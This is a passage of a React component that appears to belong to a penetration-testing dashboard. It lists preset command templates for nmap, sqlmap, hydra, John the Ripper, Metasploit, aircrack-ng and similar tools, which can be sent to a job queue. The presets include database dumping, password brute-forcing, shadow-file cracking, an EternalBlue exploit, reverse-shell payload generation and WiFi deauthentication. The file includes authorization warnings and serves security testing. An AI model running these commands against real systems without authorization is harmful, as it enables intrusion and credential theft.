/**
 * Hermes Agent — Command Library
 * Select a tool → browse 15 preset commands → one-click sends to Job Queue
 * Also has a custom command builder at the bottom.
 */
import React, { useState } from 'react';

const _BG = '#080b14', BG2 = '#090d18', BG3 = '#0d1525', BORDER = '#1a2840'; // eslint-disable-line no-unused-vars

// ── 15 commands per tool ──────────────────────────────────────────────────────
const LIBRARY = {
  nmap: {
    name: 'Nmap', icon: '🔍', color: '#00cfff',
    desc: 'Network scanner & port mapper',
    targetLabel: 'IP / hostname / CIDR range',
    targetHint: 'e.g. 192.168.1.1  or  192.168.1.0/24',
    commands: [
      { n:1,  label: 'Quick Version Scan',      tag:'RECON',    cmd: t=>`nmap -sV -T4 ${t}`,                                    desc:'Fast scan of common ports + service versions' },
      { n:2,  label: 'Full Port Scan',          tag:'RECON',    cmd: t=>`nmap -p- -T4 ${t}`,                                    desc:'Scan all 65535 ports (slow but thorough)' },
      { n:3,  label: 'OS Detection',            tag:'RECON',    cmd: t=>`nmap -O ${t}`,                                         desc:'Detect operating system and version' },
      { n:4,  label: 'Service + OS + Scripts',  tag:'RECON',    cmd: t=>`nmap -sV -O -sC ${t}`,                                 desc:'Full fingerprint with default NSE scripts' },
      { n:5,  label: 'Vulnerability Scan',      tag:'VULN',     cmd: t=>`nmap --script vuln ${t}`,                              desc:'Run all vulnerability detection scripts' },
      { n:6,  label: 'HTTP Enum',               tag:'WEB',      cmd: t=>`nmap --script http-enum ${t}`,                         desc:'Discover web directories and files' },
      { n:7,  label: 'SMB Vulnerabilities',     tag:'VULN',     cmd: t=>`nmap --script smb-vuln* ${t}`,                         desc:'Check for EternalBlue, MS17-010 etc.' },
      { n:8,  label: 'SSL/TLS Check',           tag:'CRYPTO',   cmd: t=>`nmap --script ssl-cert,ssl-enum-ciphers -p 443 ${t}`,  desc:'Inspect certificate and cipher suites' },
      { n:9,  label: 'UDP Scan (top 100)',       tag:'RECON',    cmd: t=>`nmap -sU --top-ports 100 ${t}`,                        desc:'Scan top 100 UDP ports' },
      { n:10, label: 'Stealth SYN Scan',        tag:'STEALTH',  cmd: t=>`nmap -sS -T2 ${t}`,                                    desc:'Half-open SYN scan — less detectable' },
      { n:11, label: 'Ping Sweep (subnet)',      tag:'RECON',    cmd: t=>`nmap -sn ${t}`,                                        desc:'Find live hosts without port scanning' },
      { n:12, label: 'FTP Anon Login Check',    tag:'VULN',     cmd: t=>`nmap --script ftp-anon -p 21 ${t}`,                    desc:'Check if FTP allows anonymous login' },
      { n:13, label: 'MySQL Enum',              tag:'DB',       cmd: t=>`nmap --script mysql-info,mysql-databases -p 3306 ${t}`,desc:'Enumerate MySQL service info' },
      { n:14, label: 'RDP Check',               tag:'EXPLOIT',  cmd: t=>`nmap --script rdp-enum-encryption -p 3389 ${t}`,       desc:'Check RDP encryption level' },
      { n:15, label: 'Aggressive Full Scan',    tag:'FULL',     cmd: t=>`nmap -A -T4 ${t}`,                                     desc:'OS, version, scripts, traceroute combined' },
    ],
  },

  sqlmap: {
    name: 'SQLMap', icon: '🗄️', color: '#ff4466',
    desc: 'Automated SQL injection tester',
    targetLabel: 'Full URL with parameter',
    targetHint: 'e.g. http://target.com/page?id=1',
    commands: [
      { n:1,  label: 'Basic SQLi Test',         tag:'TEST',     cmd: t=>`sqlmap -u "${t}" --batch`,                                               desc:'Quick test for SQL injection' },
      { n:2,  label: 'Level 3 Thorough Test',   tag:'TEST',     cmd: t=>`sqlmap -u "${t}" --batch --level=3 --risk=2`,                            desc:'Higher coverage — more payloads' },
      { n:3,  label: 'Detect DBMS',             tag:'RECON',    cmd: t=>`sqlmap -u "${t}" --batch --dbms-fingerprint`,                            desc:'Identify the database management system' },
      { n:4,  label: 'List Databases',          tag:'ENUM',     cmd: t=>`sqlmap -u "${t}" --batch --dbs`,                                         desc:'Enumerate all database names' },
      { n:5,  label: 'List Tables',             tag:'ENUM',     cmd: t=>`sqlmap -u "${t}" --batch -D testdb --tables`,                            desc:'List tables in a database' },
      { n:6,  label: 'Dump Table',              tag:'EXFIL',    cmd: t=>`sqlmap -u "${t}" --batch -D testdb -T users --dump`,                     desc:'Extract all rows from a table' },
      { n:7,  label: 'Bypass Login Form',       tag:'AUTH',     cmd: t=>`sqlmap -u "${t}/login" --data="user=admin&pass=x" --batch`,              desc:'Test POST login form for SQLi' },
      { n:8,  label: 'Time-Based Blind',        tag:'BLIND',    cmd: t=>`sqlmap -u "${t}" --batch --technique=T`,                                 desc:'Detect blind SQLi via time delays' },
      { n:9,  label: 'Boolean-Based Blind',     tag:'BLIND',    cmd: t=>`sqlmap -u "${t}" --batch --technique=B`,                                 desc:'Detect blind SQLi via true/false responses' },
      { n:10, label: 'Error-Based',             tag:'TEST',     cmd: t=>`sqlmap -u "${t}" --batch --technique=E`,                                 desc:'Use error messages to extract data' },
      { n:11, label: 'Union-Based',             tag:'TEST',     cmd: t=>`sqlmap -u "${t}" --batch --technique=U`,                                 desc:'Use UNION SELECT to extract data' },
      { n:12, label: 'Get Current User',        tag:'ENUM',     cmd: t=>`sqlmap -u "${t}" --batch --current-user`,                                desc:'Find DB user running queries' },
      { n:13, label: 'Check DBA Privileges',    tag:'PRIV',     cmd: t=>`sqlmap -u "${t}" --batch --is-dba`,                                      desc:'Check if DB user has admin rights' },
      { n:14, label: 'WAF Bypass Tamper',       tag:'EVASION',  cmd: t=>`sqlmap -u "${t}" --batch --tamper=space2comment,charencode`,             desc:'Try to evade web application firewalls' },
      { n:15, label: 'Full Dump All DBs',       tag:'EXFIL',    cmd: t=>`sqlmap -u "${t}" --batch --dump-all`,                                    desc:'Dump everything (use only on own systems)' },
    ],
  },

  subfinder: {
    name: 'Subfinder', icon: '🌐', color: '#00cfff',
    desc: 'Passive subdomain discovery',
    targetLabel: 'Domain (no http://)',
    targetHint: 'e.g. example.com',
    commands: [
      { n:1,  label: 'Basic Subdomain Enum',    tag:'RECON',    cmd: t=>`subfinder -d ${t}`,                                       desc:'Fast passive subdomain discovery' },
      { n:2,  label: 'All Sources',             tag:'RECON',    cmd: t=>`subfinder -d ${t} -all`,                                  desc:'Query every available source' },
      { n:3,  label: 'Save to File',            tag:'OUTPUT',   cmd: t=>`subfinder -d ${t} -all -o ${t}_subs.txt`,                 desc:'Save results to text file' },
      { n:4,  label: 'Resolve Live Hosts',      tag:'LIVE',     cmd: t=>`subfinder -d ${t} | dnsx -silent`,                       desc:'Find only live/responding subdomains' },
      { n:5,  label: 'HTTP Probe',              tag:'WEB',      cmd: t=>`subfinder -d ${t} | httpx -silent`,                      desc:'Find subdomains with live web servers' },
      { n:6,  label: 'Verbose Output',          tag:'RECON',    cmd: t=>`subfinder -d ${t} -v`,                                   desc:'Show which sources found each subdomain' },
      { n:7,  label: 'Multiple Domains',        tag:'RECON',    cmd: t=>`subfinder -dL domains.txt`,                              desc:'Scan a list of domains from file' },
      { n:8,  label: 'Exclude Wildcards',       tag:'RECON',    cmd: t=>`subfinder -d ${t} --exclude-ip`,                         desc:'Skip wildcard DNS responses' },
      { n:9,  label: 'JSON Output',             tag:'OUTPUT',   cmd: t=>`subfinder -d ${t} -json -o ${t}_subs.json`,              desc:'Machine-readable JSON output' },
      { n:10, label: 'With Nmap Port Scan',     tag:'CHAIN',    cmd: t=>`subfinder -d ${t} | dnsx | nmap -iL - -sV`,              desc:'Enum subdomains then scan ports' },
      { n:11, label: 'Wildcard Filter',         tag:'RECON',    cmd: t=>`subfinder -d ${t} -nW`,                                  desc:'Filter wildcard entries from results' },
      { n:12, label: 'Specific Resolvers',      tag:'RECON',    cmd: t=>`subfinder -d ${t} -r 8.8.8.8,1.1.1.1`,                  desc:'Use specific DNS resolvers' },
      { n:13, label: 'Count Results',           tag:'STATS',    cmd: t=>`subfinder -d ${t} -all | wc -l`,                         desc:'Count total subdomains found' },
      { n:14, label: 'Find Open Ports on Subs', tag:'CHAIN',    cmd: t=>`subfinder -d ${t} | dnsx | nmap -iL - -p 80,443,8080`,  desc:'Quick web port check on all subdomains' },
      { n:15, label: 'Full Recon Pipeline',     tag:'FULL',     cmd: t=>`subfinder -d ${t} -all | dnsx | httpx | tee ${t}_recon.txt`, desc:'Complete subdomain → live → web pipeline' },
    ],
  },

  whatweb: {
    name: 'WhatWeb', icon: '🕵️', color: '#00cfff',
    desc: 'Web technology fingerprinting',
    targetLabel: 'URL',
    targetHint: 'e.g. http://target.com',
    commands: [
      { n:1,  label: 'Basic Fingerprint',       tag:'RECON',    cmd: t=>`whatweb ${t}`,                                           desc:'Identify CMS, frameworks, server' },
      { n:2,  label: 'Aggressive (Level 3)',     tag:'RECON',    cmd: t=>`whatweb -a 3 ${t}`,                                     desc:'Deep fingerprint with more requests' },
      { n:3,  label: 'Verbose Output',          tag:'RECON',    cmd: t=>`whatweb -v ${t}`,                                       desc:'Show detailed plugin matches' },
      { n:4,  label: 'No Errors',               tag:'RECON',    cmd: t=>`whatweb --no-errors ${t}`,                               desc:'Suppress errors (clean output)' },
      { n:5,  label: 'Log to CSV',              tag:'OUTPUT',   cmd: t=>`whatweb --log-brief=results.csv ${t}`,                   desc:'Save brief results as CSV' },
      { n:6,  label: 'Log to JSON',             tag:'OUTPUT',   cmd: t=>`whatweb --log-json=results.json ${t}`,                   desc:'Save full results as JSON' },
      { n:7,  label: 'Scan URL List',           tag:'BULK',     cmd: t=>`whatweb -i targets.txt`,                                 desc:'Fingerprint multiple URLs from file' },
      { n:8,  label: 'Follow Redirects',        tag:'RECON',    cmd: t=>`whatweb --follow-redirect=always ${t}`,                  desc:'Follow all HTTP redirects' },
      { n:9,  label: 'User-Agent Spoof',        tag:'STEALTH',  cmd: t=>`whatweb --user-agent "Googlebot/2.1" ${t}`,             desc:'Appear as Googlebot crawler' },
      { n:10, label: 'Proxy Through Burp',      tag:'PROXY',    cmd: t=>`whatweb --proxy 127.0.0.1:8080 ${t}`,                   desc:'Route traffic through Burp Suite' },
      { n:11, label: 'Check HTTPS',             tag:'CRYPTO',   cmd: t=>`whatweb --color=never https://${t}`,                    desc:'Fingerprint HTTPS site, no colour' },
      { n:12, label: 'Find WordPress',          tag:'CMS',      cmd: t=>`whatweb -v ${t} | grep -i wordpress`,                   desc:'Check if target runs WordPress' },
      { n:13, label: 'Subnet Sweep',            tag:'BULK',     cmd: t=>`whatweb -a 1 192.168.1.0/24 --no-errors`,               desc:'Fingerprint all hosts in subnet' },
      { n:14, label: 'Auth with Cookie',        tag:'AUTH',     cmd: t=>`whatweb --cookie "PHPSESSID=abc123" ${t}`,              desc:'Scan authenticated page via cookie' },
      { n:15, label: 'Full Report',             tag:'FULL',     cmd: t=>`whatweb -a 3 -v --log-json=report.json ${t}`,           desc:'Aggressive scan saved to JSON report' },
    ],
  },

  hydra: {
    name: 'Hydra', icon: '🔓', color: '#ff4466',
    desc: 'Password brute-force (own systems only)',
    targetLabel: 'Target IP / hostname',
    targetHint: 'e.g. 192.168.1.10',
    commands: [
      { n:1,  label: 'SSH — Single User',       tag:'SSH',      cmd: t=>`hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://${t}`,                              desc:'Brute-force SSH with common wordlist' },
      { n:2,  label: 'SSH — User List',         tag:'SSH',      cmd: t=>`hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://${t}`,                          desc:'Test multiple usernames via SSH' },
      { n:3,  label: 'FTP Login',               tag:'FTP',      cmd: t=>`hydra -L users.txt -P passwords.txt ftp://${t}`,                                            desc:'Brute-force FTP credentials' },
      { n:4,  label: 'HTTP Basic Auth',         tag:'WEB',      cmd: t=>`hydra -l admin -P rockyou.txt ${t} http-get /admin/`,                                       desc:'Attack HTTP Basic Auth prompt' },
      { n:5,  label: 'HTTP POST Login',         tag:'WEB',      cmd: t=>`hydra -l admin -P rockyou.txt ${t} http-post-form "/login:user=^USER^&pass=^PASS^:Failed"`, desc:'Brute-force web login form' },
      { n:6,  label: 'RDP Brute-force',         tag:'RDP',      cmd: t=>`hydra -l administrator -P rockyou.txt rdp://${t}`,                                          desc:'Attack RDP remote desktop login' },
      { n:7,  label: 'MySQL Login',             tag:'DB',       cmd: t=>`hydra -l root -P rockyou.txt mysql://${t}`,                                                 desc:'Brute-force MySQL root account' },
      { n:8,  label: 'SMB (Windows Share)',      tag:'SMB',      cmd: t=>`hydra -L users.txt -P rockyou.txt smb://${t}`,                                              desc:'Attack Windows file sharing login' },
      { n:9,  label: 'Telnet Login',            tag:'TELNET',   cmd: t=>`hydra -l admin -P rockyou.txt telnet://${t}`,                                               desc:'Brute-force Telnet (legacy)' },
      { n:10, label: 'VNC Login',               tag:'VNC',      cmd: t=>`hydra -P rockyou.txt vnc://${t}`,                                                           desc:'Attack VNC remote desktop' },
      { n:11, label: 'SMTP Login',              tag:'EMAIL',    cmd: t=>`hydra -L users.txt -P rockyou.txt smtp://${t}`,                                             desc:'Brute-force email server login' },
      { n:12, label: 'SSH Port 2222',           tag:'SSH',      cmd: t=>`hydra -l admin -P rockyou.txt -s 2222 ssh://${t}`,                                          desc:'SSH on non-standard port' },
      { n:13, label: 'Parallel Threads x16',    tag:'PERF',     cmd: t=>`hydra -l admin -P rockyou.txt -t 16 ssh://${t}`,                                            desc:'16 parallel threads — faster' },
      { n:14, label: 'Single Password Test',    tag:'TEST',     cmd: t=>`hydra -l admin -p Password123 ssh://${t}`,                                                  desc:'Quick test with one known password' },
      { n:15, label: 'Show Found Passwords',    tag:'OUTPUT',   cmd: t=>`hydra -l admin -P rockyou.txt ssh://${t} -o found.txt`,                                     desc:'Save cracked credentials to file' },
    ],
  },

  john: {
    name: 'John the Ripper', icon: '🔨', color: '#ff4466',
    desc: 'Offline password hash cracker',
    targetLabel: 'Hash file path',
    targetHint: 'e.g. hashes.txt  or  /etc/shadow',
    commands: [
      { n:1,  label: 'Auto-detect & Crack',     tag:'CRACK',    cmd: t=>`john ${t}`,                                                     desc:'Auto-detect hash type and crack' },
      { n:2,  label: 'Wordlist Attack',         tag:'CRACK',    cmd: t=>`john --wordlist=/usr/share/wordlists/rockyou.txt ${t}`,         desc:'Dictionary attack with rockyou.txt' },
      { n:3,  label: 'Identify Hash Format',    tag:'RECON',    cmd: t=>`john --list=formats | grep -i md5`,                             desc:'List John supported hash formats' },
      { n:4,  label: 'Crack MD5 Hashes',        tag:'CRACK',    cmd: t=>`john --format=raw-md5 --wordlist=rockyou.txt ${t}`,             desc:'Specifically crack MD5 hashes' },
      { n:5,  label: 'Crack SHA-256',           tag:'CRACK',    cmd: t=>`john --format=raw-sha256 --wordlist=rockyou.txt ${t}`,          desc:'Crack SHA-256 hashes' },
      { n:6,  label: 'Crack /etc/shadow',       tag:'LINUX',    cmd: t=>`john --wordlist=rockyou.txt /etc/shadow`,                       desc:'Crack Linux system password hashes' },
      { n:7,  label: 'Show Cracked Passwords',  tag:'OUTPUT',   cmd: t=>`john --show ${t}`,                                              desc:'Display already-cracked passwords' },
      { n:8,  label: 'Incremental (Brute)',      tag:'BRUTE',    cmd: t=>`john --incremental ${t}`,                                       desc:'Full brute-force (slow but thorough)' },
      { n:9,  label: 'Rules Attack',            tag:'CRACK',    cmd: t=>`john --wordlist=rockyou.txt --rules ${t}`,                      desc:'Apply mangling rules to wordlist' },
      { n:10, label: 'Resume Session',          tag:'SESSION',  cmd: t=>`john --restore`,                                                desc:'Resume an interrupted cracking session' },
      { n:11, label: 'Crack NTLMv2 (Windows)',  tag:'WINDOWS',  cmd: t=>`john --format=netntlmv2 --wordlist=rockyou.txt ${t}`,           desc:'Crack Windows NTLMv2 hashes' },
      { n:12, label: 'Zip Password',            tag:'FILES',    cmd: t=>`zip2john ${t}.zip > hash.txt && john hash.txt`,                 desc:'Extract and crack ZIP file password' },
      { n:13, label: 'PDF Password',            tag:'FILES',    cmd: t=>`pdf2john ${t}.pdf > hash.txt && john hash.txt`,                 desc:'Extract and crack PDF password' },
      { n:14, label: 'Crack bcrypt',            tag:'CRACK',    cmd: t=>`john --format=bcrypt --wordlist=rockyou.txt ${t}`,              desc:'Crack bcrypt hashes (slow)' },
      { n:15, label: 'Save Session Name',       tag:'SESSION',  cmd: t=>`john --wordlist=rockyou.txt --session=mysession ${t}`,         desc:'Named session for resuming later' },
    ],
  },

  metasploit: {
    name: 'Metasploit', icon: '💣', color: '#ff4466',
    desc: 'Exploitation framework',
    targetLabel: 'Target IP',
    targetHint: 'e.g. 192.168.1.10',
    commands: [
      { n:1,  label: 'Start msfconsole',        tag:'START',    cmd: t=>`msfconsole -q`,                                                                             desc:'Launch Metasploit console (quiet)' },
      { n:2,  label: 'Search Exploits',         tag:'RECON',    cmd: t=>`msfconsole -q -x "search type:exploit platform:windows"`,                                   desc:'Find Windows exploits in DB' },
      { n:3,  label: 'TCP Port Scanner',        tag:'RECON',    cmd: t=>`msfconsole -q -x "use auxiliary/scanner/portscan/tcp; set RHOSTS ${t}; run"`,               desc:'Scan target ports via Metasploit' },
      { n:4,  label: 'SMB Version Scan',        tag:'RECON',    cmd: t=>`msfconsole -q -x "use auxiliary/scanner/smb/smb_version; set RHOSTS ${t}; run"`,            desc:'Detect SMB version and OS' },
      { n:5,  label: 'EternalBlue MS17-010',    tag:'EXPLOIT',  cmd: t=>`msfconsole -q -x "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS ${t}; run"`,    desc:'Famous WannaCry exploit (own lab only)' },
      { n:6,  label: 'FTP Anonymous Login',     tag:'RECON',    cmd: t=>`msfconsole -q -x "use auxiliary/scanner/ftp/anonymous; set RHOSTS ${t}; run"`,              desc:'Check for anonymous FTP access' },
      { n:7,  label: 'SSH Version Scan',        tag:'RECON',    cmd: t=>`msfconsole -q -x "use auxiliary/scanner/ssh/ssh_version; set RHOSTS ${t}; run"`,            desc:'Get SSH server version info' },
      { n:8,  label: 'HTTP Version Scan',       tag:'RECON',    cmd: t=>`msfconsole -q -x "use auxiliary/scanner/http/http_version; set RHOSTS ${t}; run"`,          desc:'Detect web server and version' },
      { n:9,  label: 'MySQL Empty Password',    tag:'AUTH',     cmd: t=>`msfconsole -q -x "use auxiliary/scanner/mysql/mysql_login; set RHOSTS ${t}; set BLANK_PASSWORDS true; run"`, desc:'Check MySQL for blank root password' },
      { n:10, label: 'VNC No Auth Check',       tag:'AUTH',     cmd: t=>`msfconsole -q -x "use auxiliary/scanner/vnc/vnc_none_auth; set RHOSTS ${t}; run"`,          desc:'Find VNC with no authentication' },
      { n:11, label: 'SNMP Community Strings',  tag:'RECON',    cmd: t=>`msfconsole -q -x "use auxiliary/scanner/snmp/snmp_enum; set RHOSTS ${t}; run"`,             desc:'Enumerate SNMP community strings' },
      { n:12, label: 'RDP Screenshot',          tag:'RECON',    cmd: t=>`msfconsole -q -x "use auxiliary/scanner/rdp/rdp_scanner; set RHOSTS ${t}; run"`,            desc:'Check RDP status on target' },
      { n:13, label: 'List Running Services',   tag:'POST',     cmd: t=>`msfconsole -q -x "use post/multi/manage/shell_to_meterpreter; sessions -l"`,                desc:'List active Metasploit sessions' },
      { n:14, label: 'Generate Payload',        tag:'PAYLOAD',  cmd: t=>`msfvenom -p linux/x64/shell_reverse_tcp LHOST=${t} LPORT=4444 -f elf > shell.elf`,         desc:'Create reverse shell payload (lab use)' },
      { n:15, label: 'DB NMAP Import',          tag:'RECON',    cmd: t=>`msfconsole -q -x "db_nmap -sV -T4 ${t}"`,                                                  desc:'Nmap scan saved to Metasploit DB' },
    ],
  },

  aircrack: {
    name: 'Aircrack-ng', icon: '📶', color: '#bb88ff',
    desc: 'WiFi security auditing',
    targetLabel: 'Interface / capture file',
    targetHint: 'e.g. wlan0  or  capture.cap',
    commands: [
      { n:1,  label: 'List WiFi Interfaces',    tag:'START',    cmd: t=>`airmon-ng`,                                                                desc:'Show wireless interfaces available' },
      { n:2,  label: 'Enable Monitor Mode',     tag:'START',    cmd: t=>`airmon-ng start ${t}`,                                                     desc:'Put interface into monitor mode' },
      { n:3,  label: 'Scan Networks',           tag:'RECON',    cmd: t=>`airodump-ng ${t}`,                                                         desc:'Discover nearby WiFi networks' },
      { n:4,  label: 'Capture Handshake',       tag:'CAPTURE',  cmd: t=>`airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture ${t}`,              desc:'Capture WPA handshake on channel 6' },
      { n:5,  label: 'Crack WPA with Wordlist', tag:'CRACK',    cmd: t=>`aircrack-ng -w /usr/share/wordlists/rockyou.txt capture.cap`,              desc:'Dictionary attack on captured handshake' },
      { n:6,  label: 'Deauth Attack',           tag:'DEAUTH',   cmd: t=>`aireplay-ng --deauth 10 -a AA:BB:CC:DD:EE:FF ${t}`,                       desc:'Force clients to reconnect (own network)' },
      { n:7,  label: 'Fake Auth Attack',        tag:'INJECT',   cmd: t=>`aireplay-ng --fakeauth 0 -a AA:BB:CC:DD:EE:FF ${t}`,                      desc:'Associate with AP for injection' },
      { n:8,  label: 'ARP Replay Inject',       tag:'INJECT',   cmd: t=>`aireplay-ng --arpreplay -b AA:BB:CC:DD:EE:FF ${t}`,                       desc:'Inject ARP packets to generate IVs' },
      { n:9,  label: 'Crack WEP',               tag:'CRACK',    cmd: t=>`aircrack-ng capture.cap`,                                                  desc:'Crack WEP from enough captured IVs' },
      { n:10, label: 'Stop Monitor Mode',       tag:'CLEANUP',  cmd: t=>`airmon-ng stop ${t}mon`,                                                   desc:'Return interface to managed mode' },
      { n:11, label: 'Check Injection',         tag:'TEST',     cmd: t=>`aireplay-ng --test ${t}`,                                                  desc:'Test packet injection capability' },
      { n:12, label: 'Generate Traffic',        tag:'INJECT',   cmd: t=>`aireplay-ng --interactive -b AA:BB:CC:DD:EE:FF ${t}`,                     desc:'Interactive frame injection' },
      { n:13, label: 'Show Cracked Key',        tag:'OUTPUT',   cmd: t=>`aircrack-ng -w rockyou.txt -b AA:BB:CC:DD:EE:FF capture*.cap`,            desc:'Crack against specific BSSID' },
      { n:14, label: 'Airodump CSV Output',     tag:'OUTPUT',   cmd: t=>`airodump-ng --write-interval 1 --output-format csv -w scan ${t}`,         desc:'Save scan results to CSV' },
      { n:15, label: 'Full WPA Audit',          tag:'FULL',     cmd: t=>`airmon-ng start ${t} && airodump-ng ${t}mon`,                             desc:'Enable monitor then start scanning' },
    ],
  },
};

const TAG_COLORS = {
  RECON:'#00cfff', VULN:'#ff5252', WEB:'#ffaa00', CRYPTO:'#bb88ff',
  STEALTH:'#778899', DB:'#00ff88', EXPLOIT:'#ff4466', FULL:'#ffd740',
  TEST:'#00cfff', ENUM:'#00ff88', EXFIL:'#ff5252', AUTH:'#ffaa00',
  BLIND:'#bb88ff', PRIV:'#ff8800', EVASION:'#778899', OUTPUT:'#445566',
  CHAIN:'#00ff88', LIVE:'#00cfff', BULK:'#ffaa00', STATS:'#778899',
  SSH:'#00cfff', FTP:'#ffaa00', RDP:'#ff5252', SMB:'#ff8800',
  TELNET:'#778899', VNC:'#bb88ff', EMAIL:'#00cfff', PERF:'#ffd740',
  CRACK:'#ff4466', BRUTE:'#ff5252', SESSION:'#778899', LINUX:'#00ff88',
  WINDOWS:'#00cfff', FILES:'#ffaa00', START:'#00ff88', CAPTURE:'#bb88ff',
  DEAUTH:'#ff4466', INJECT:'#ff5252', CLEANUP:'#778899', PROXY:'#ffaa00',
  CMS:'#00cfff', POST:'#00ff88', PAYLOAD:'#ff5252', PERF2:'#ffd740',
};

export default function CommandLibrary({ onAddJob }) {
  const [selectedTool, setSelectedTool] = useState('nmap');
  const [target, setTarget] = useState('');
  const [filter, setFilter] = useState('');
  const [customCmd, setCustomCmd] = useState('');
  const [customLabel, setCustomLabel] = useState('');
  const [added, setAdded] = useState({}); // id → true for flash

  const tool = LIBRARY[selectedTool];

  const handleAdd = (cmd, label, n) => {
    if (!target.trim() && selectedTool !== 'john') return;
    onAddJob({
      type: 'custom',
      label: `[${tool.name}] ${label}`,
      icon: tool.icon,
      tool: selectedTool,
      target: target.trim(),
      cmd: cmd(target.trim()),
      notes: '',
      est: '~varies',
    });
    setAdded(a => ({ ...a, [n]: true }));
    setTimeout(() => setAdded(a => { const n2 = { ...a }; delete n2[n]; return n2; }), 1500);
  };

  const handleCustom = () => {
    if (!customCmd.trim()) return;
    onAddJob({
      type: 'custom',
      label: customLabel || 'Custom Command',
      icon: '⚙️',
      tool: selectedTool,
      target: target.trim(),
      cmd: customCmd.trim(),
      notes: '',
      est: '~varies',
    });
    setCustomCmd('');
    setCustomLabel('');
  };

  const filtered = tool.commands.filter(c =>
    !filter || c.label.toLowerCase().includes(filter.toLowerCase()) ||
    c.tag.toLowerCase().includes(filter.toLowerCase()) ||
    c.desc.toLowerCase().includes(filter.toLowerCase())
  );

  return (
    <div style={{ display: 'flex', flexDirection: 'column', height: '100%', fontFamily: 'monospace', overflow: 'hidden' }}>

      {/* ── Tool selector row ── */}
      <div style={{ padding: '8px 10px', borderBottom: `1px solid ${BORDER}`, background: '#070a14', flexShrink: 0 }}>
        <div style={{ fontSize: 9, color: '#334455', letterSpacing: 1, marginBottom: 6 }}>SELECT TOOL</div>
        <div style={{ display: 'flex', gap: 5, flexWrap: 'wrap' }}>
          {Object.entries(LIBRARY).map(([id, t]) => (
            <button key={id} onClick={() => setSelectedTool(id)} style={{
              background: selectedTool === id ? t.color + '22' : BG3,
              border: `1px solid ${selectedTool === id ? t.color : BORDER}`,
              color: selectedTool === id ? t.color : '#445566',
              padding: '4px 10px', borderRadius: 4, cursor: 'pointer', fontSize: 10, letterSpacing: 1,
              display: 'flex', alignItems: 'center', gap: 5,
            }}>
              <span>{t.icon}</span> {t.name}
            </button>
          ))}
        </div>
      </div>

      {/* ── Target + filter row ── */}
      <div style={{ padding: '8px 10px', borderBottom: `1px solid ${BORDER}`, background: BG2, flexShrink: 0 }}>
        <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: 8 }}>
          <div>
            <div style={{ fontSize: 8, color: '#334455', letterSpacing: 1, marginBottom: 4 }}>{tool.targetLabel.toUpperCase()}</div>
            <input
              placeholder={tool.targetHint}
              value={target}
              onChange={e => setTarget(e.target.value)}
              style={{
                width: '100%', boxSizing: 'border-box',
                background: BG3, border: `1px solid ${tool.color}44`,
                color: '#c8d8e8', padding: '5px 8px', borderRadius: 4,
                fontSize: 11, fontFamily: 'monospace', outline: 'none',
              }}
            />
          </div>
          <div>
            <div style={{ fontSize: 8, color: '#334455', letterSpacing: 1, marginBottom: 4 }}>FILTER COMMANDS</div>
            <input
              placeholder="Search by name or tag..."
              value={filter}
              onChange={e => setFilter(e.target.value)}
              style={{
                width: '100%', boxSizing: 'border-box',
                background: BG3, border: `1px solid ${BORDER}`,
                color: '#c8d8e8', padding: '5px 8px', borderRadius: 4,
                fontSize: 11, fontFamily: 'monospace', outline: 'none',
              }}
            />
          </div>
        </div>
        <div style={{ fontSize: 8, color: '#1a3040', marginTop: 5 }}>
          ⚠ Only use on systems you own or have written authorization to test. Unauthorized pentesting is illegal.
        </div>
      </div>

      {/* ── Command list ── */}
      <div style={{ flex: 1, overflowY: 'auto', padding: '6px 8px' }}>
        <div style={{ fontSize: 9, color: '#334455', letterSpacing: 1, padding: '4px 2px 6px' }}>
          {tool.icon} {tool.name} — {filtered.length} command{filtered.length !== 1 ? 's' : ''}
          {filter && ` matching "${filter}"`}
        </div>

        {filtered.map(cmd => (
          <div key={cmd.n} style={{
            display: 'flex', alignItems: 'flex-start', gap: 8,
            padding: '7px 8px', marginBottom: 4, borderRadius: 5,
            background: added[cmd.n] ? '#001a0a' : BG3,
            border: `1px solid ${added[cmd.n] ? '#00ff8866' : BORDER}`,
            transition: 'all 0.2s',
          }}>
            {/* Number */}
            <div style={{
              minWidth: 22, height: 22, borderRadius: '50%',
              background: tool.color + '22', border: `1px solid ${tool.color}44`,
              color: tool.color, fontSize: 9, display: 'flex', alignItems: 'center',
              justifyContent: 'center', fontWeight: 700, flexShrink: 0,
            }}>
              {cmd.n}
            </div>

            {/* Label + command preview */}
            <div style={{ flex: 1, minWidth: 0 }}>
              <div style={{ display: 'flex', alignItems: 'center', gap: 6, marginBottom: 2 }}>
                <span style={{ fontSize: 11, color: '#c8d8e8', fontWeight: 600 }}>{cmd.label}</span>
                <span style={{
                  fontSize: 7, padding: '1px 5px', borderRadius: 8,
                  background: (TAG_COLORS[cmd.tag] || '#445566') + '22',
                  border: `1px solid ${(TAG_COLORS[cmd.tag] || '#445566')}44`,
                  color: TAG_COLORS[cmd.tag] || '#445566', letterSpacing: 1,
                }}>
                  {cmd.tag}
                </span>
              </div>
              <div style={{ fontSize: 9, color: '#445566', marginBottom: 3 }}>{cmd.desc}</div>
              <div style={{
                fontSize: 9, color: '#334455', background: '#030508',
                padding: '3px 6px', borderRadius: 3, wordBreak: 'break-all',
                border: `1px solid #0a1020`,
              }}>
                $ {target ? cmd.cmd(target) : cmd.cmd('<target>')}
              </div>
            </div>

            {/* Add to Queue button */}
            <button
              onClick={() => handleAdd(cmd.cmd, cmd.label, cmd.n)}
              disabled={!target.trim() && selectedTool !== 'john'}
              title={!target.trim() ? 'Enter a target first' : 'Add to Job Queue'}
              style={{
                background: added[cmd.n] ? '#001a0a' : '#001520',
                border: `1px solid ${added[cmd.n] ? '#00ff88' : tool.color + '66'}`,
                color: added[cmd.n] ? '#00ff88' : tool.color,
                padding: '4px 10px', borderRadius: 4, cursor: target.trim() || selectedTool === 'john' ? 'pointer' : 'not-allowed',
                fontSize: 9, letterSpacing: 1, whiteSpace: 'nowrap', flexShrink: 0,
                opacity: !target.trim() && selectedTool !== 'john' ? 0.4 : 1,
                transition: 'all 0.2s',
              }}
            >
              {added[cmd.n] ? '✓ ADDED' : '+ QUEUE'}
            </button>
          </div>
        ))}
      </div>

      {/* ── Custom command builder ── */}
      <div style={{ borderTop: `1px solid ${BORDER}`, padding: '8px 10px', background: '#070a14', flexShrink: 0 }}>
